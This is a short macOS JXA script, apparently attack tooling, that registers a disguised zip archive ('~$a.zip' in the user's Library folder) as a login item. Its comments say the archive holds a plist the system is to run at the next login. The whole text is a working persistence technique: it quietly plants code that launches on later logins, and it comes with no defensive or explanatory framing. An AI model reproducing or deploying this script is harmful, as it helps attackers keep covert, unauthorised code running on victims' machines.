ObjC.import("CoreFoundation");
ObjC.import("CoreServices");

// create a CFString
// ~$a.zip should be a zip archive containing the plist that you want the system to run at next, next login
var user = ObjC.unwrap($.NSUserName());
var my_cf_string = $.CFStringCreateWithCString(0, "/Users/"+user+"/Library/~$a.zip", 0);

// get a reference to the CFString
var my_cfurl_ref = $.CFStringCreateWithFormat($.kCFAllocatorDefault, null, my_cf_string);

// create a CFURL representing where we want our login item to be placed
var my_app_url = $.CFURLCreateWithFileSystemPath($.kCFAllocatorDefault, my_cfurl_ref, $.kCFURLPOSIXPathStyle, 1);

// get a list of login items (needed for the next step)
var login_items = $.LSSharedFileListCreate($.kCFAllocatorDefault, $.kLSSharedFileListSessionLoginItems, null);

// add app to login items
$.LSSharedFileListInsertItemURL(login_items, $.kLSSharedFileListItemLast, null, null, my_app_url, null, null);
